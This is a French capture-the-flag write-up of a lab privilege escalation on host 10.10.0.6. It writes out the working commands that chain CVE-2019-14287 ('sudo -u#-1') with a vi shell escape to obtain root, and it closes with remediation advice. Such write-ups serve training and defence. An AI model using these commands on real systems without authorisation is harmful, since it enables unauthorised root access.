# Musa Troglodytarum #2

- **Catégorie :** privilege escalation
- **Difficulté :** easy (1000 pts)
- **Cible :** `10.10.0.6` (le_bananier_des_montagnes)
- **Objectif :** récupérer le `root.txt`
- **Pré-requis :** accès shell en tant que `gabriel` (cf. Musa Troglodytarum #1)
- **Flag :** `EPI{********}`

---

## Résumé de la chaîne d'exploitation

```
Shell utilisateur "gabriel" (obtenu au challenge #1)
  └─> énumération sudo (sudo -l)  →  règle NOPASSWD sur /usr/bin/vi (ALL, !root)
        └─> indice note.txt : paquet "sudo" volontairement obsolète  →  CVE-2019-14287
              └─> contournement du !root via UID -1 :  sudo -u#-1 /usr/bin/vi ...
                    └─> GTFOBins : évasion de shell depuis vi (:!/bin/bash)
                          └─> shell root  →  /root/root.txt  🏁
```

---

## Techniques utilisées

- Énumération des privilèges sudo (`sudo -l`)
- Analyse d'indice / OSINT sur les messages laissés (`note.txt`)
- Exploitation de CVE connue (CVE-2019-14287 - contournement de la restriction utilisateur de sudo)
- Évasion de shell via binaire autorisé (GTFOBins - `vi`)
- Élévation de privilèges (user → root)

## Outils utilisés

`sudo`, `vi`, `id`, `cat`

---

## 1. Reconnaissance locale - énumération des privilèges sudo

Une fois le shell `gabriel` obtenu (challenge #1), le premier réflexe pour l'escalade de privilèges est de vérifier ce que l'utilisateur est autorisé à exécuter via `sudo`.

```bash
cat note.txt
sudo -l
```

```
# note.txt
I haven't find a way to update that specific package...
Oh well, old is retro right? And retro is hype, right?

# sudo -l
User gabriel may run the following commands on le_bananier_des_montagnes:
    (ALL, !root) NOPASSWD: /usr/bin/vi /home/gabriel/user.txt
```

**Analyse :** deux informations clés se combinent.

- **`note.txt`** est un indice délibéré : un paquet « ne peut pas être mis à jour » et reste « vieux ». En contexte privesc, un paquet obsolète = **CVE non patchée**. Le paquet visé est `sudo` lui-même.
- **La règle sudo** autorise `gabriel` à lancer `/usr/bin/vi /home/gabriel/user.txt` **sans mot de passe** (`NOPASSWD`), en tant que **n'importe quel utilisateur SAUF root** (`(ALL, !root)`).

Deux failles vont s'empiler pour transformer cette règle « inoffensive » en shell root.

---

## 2. Faille n°1 - GTFOBins : évasion de shell via `vi`

`vi`/`vim` dispose d'un mode commande permettant d'exécuter des commandes système (`:!<commande>`) ou de spawner un shell (`:shell`). Si `vi` est lancé avec des privilèges élevés (via sudo), le shell qu'il ouvre **hérite de ces privilèges**.

C'est un classique référencé sur **[GTFOBins](https://gtfobins.github.io/gtfobins/vi/)**. À lui seul, ce point permettrait déjà d'exécuter du code - mais avec la règle actuelle, le shell tournerait comme un utilisateur non-root (le `!root` bloque). D'où la seconde faille.

---

## 3. Faille n°2 - CVE-2019-14287 : contournement du `!root`

**Principe de la CVE :** la règle interdit explicitement `root` (`!root`), mais `sudo` identifie l'utilisateur cible par son **UID**, pas par son nom. En versions vulnérables (`sudo < 1.8.28`), demander l'UID **`-1`** provoque une erreur de conversion : `-1` est interprété comme **`0`**, c'est-à-dire **root**.

Le contournement est double :
- `-1` (et `4294967295`) est résolu en UID `0` → on obtient bien les privilèges root ;
- mais la valeur `-1` **n'est jamais littéralement « root »** dans la vérification de la politique, donc la restriction `!root` est **contournée**.

C'est exactement ce que l'indice `note.txt` pointait : le paquet `sudo` volontairement laissé obsolète.

**Syntaxe :**

```bash
sudo -u#-1 <commande>
```

---

## 4. Exploitation - combinaison des deux failles

```bash
sudo -u#-1 /usr/bin/vi /home/gabriel/user.txt
```

- `-u#-1` : exécute en tant qu'UID `-1` → résolu en UID `0` (root) à cause de CVE-2019-14287, tout en échappant au filtre `!root`.
- `vi` s'ouvre donc **en root**.

Une fois dans `vi`, on utilise l'évasion de shell GTFOBins en mode commande :

```
:!/bin/bash
```

> Alternative si le shell rend la main à `vi` : `:set shell=/bin/bash` puis `:shell`.

**Résultat :** shell root.

```bash
id
```

```
root@le_bananier_des_montagnes:/home/gabriel#
# uid=0(root)
```

Le prompt confirme `root@...` → l'escalade a réussi.

---

## 5. Récupération du flag

```bash
cd /root
ls
cat root.txt
```

```
root.txt  scripts
EPI{********}
```

🏁 **Challenge validé.** Root obtenu.

---

## Remédiations (bonnes pratiques défensives)

- **Mettre à jour `sudo`** (≥ 1.8.28) : CVE-2019-14287 est corrigée depuis longtemps. Un paquet obsolète est la cause racine de tout le privesc.
- **Éviter d'autoriser des éditeurs via sudo** : `vi`, `vim`, `nano`, `less`, `more`… permettent tous une évasion de shell (cf. GTFOBins). Si un éditeur doit être autorisé, préférer `sudoedit` / `sudo -e`, conçu pour ça.
- **Ne jamais se fier aux listes négatives (`!root`)** pour restreindre sudo : elles sont fragiles et contournables. Définir explicitement l'utilisateur cible autorisé (`runas_user`) plutôt qu'une exclusion.
- **Principe du moindre privilège** : la règle NOPASSWD sur un binaire aussi puissant qu'un éditeur, même limitée à un fichier, ouvre un vecteur d'escalade complet.
